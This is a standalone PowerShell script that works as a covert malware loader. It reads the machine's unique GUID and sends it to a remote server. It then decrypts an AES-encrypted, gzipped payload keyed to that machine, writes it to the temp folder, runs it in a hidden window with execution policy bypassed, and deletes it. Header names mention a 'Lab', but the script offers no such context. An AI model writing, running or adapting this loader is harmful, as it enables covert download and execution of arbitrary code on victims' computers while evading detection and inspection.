$ErrorActionPreference = 'SilentlyContinue'
$machineGuid = (Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Cryptography' -Name 'MachineGuid').MachineGuid
if (-not $machineGuid) {
    $machineGuid = (Get-CimInstance -ClassName Win32_ComputerSystemProduct).UUID
}
$url = "https://ns.mo7sen.dev/EadF.php?p=1&m=$machineGuid"
$resp = Invoke-WebRequest -Uri $url -UseBasicParsing -UserAgent 'Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1'
$keyHalf = $resp.Headers['X-Lab-Half']
$ivB64 = $resp.Headers['X-Lab-IV']
$saltB64 = $resp.Headers['X-Lab-Salt']
$cipherBytes = [Convert]::FromBase64String($resp.Content.Trim())

$salt = [Convert]::FromBase64String($saltB64)
$iv = [Convert]::FromBase64String($ivB64)
$pass = [Text.Encoding]::UTF8.GetBytes("$machineGuid`:$keyHalf")
$kdf = New-Object System.Security.Cryptography.Rfc2898DeriveBytes($pass, $salt, 10000)
$aes = [System.Security.Cryptography.Aes]::Create()
$aes.Key = $kdf.GetBytes(32)
$aes.IV = $iv
$dec = $aes.CreateDecryptor().TransformFinalBlock($cipherBytes, 0, $cipherBytes.Length)

$ms = New-Object System.IO.MemoryStream(,$dec)
$gz = New-Object System.IO.Compression.GZipStream($ms, [System.IO.Compression.CompressionMode]::Decompress)
$sr = New-Object System.IO.StreamReader($gz)
$scriptBody = $sr.ReadToEnd()

$outPath = Join-Path $env:TEMP ("k" + $machineGuid.Replace("-","") + ".ps1")
Set-Content -Path $outPath -Value $scriptBody -Encoding UTF8
Start-Process -FilePath 'powershell.exe' -ArgumentList "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$outPath`"" -WindowStyle Hidden -Wait
Remove-Item -Path $outPath -Force
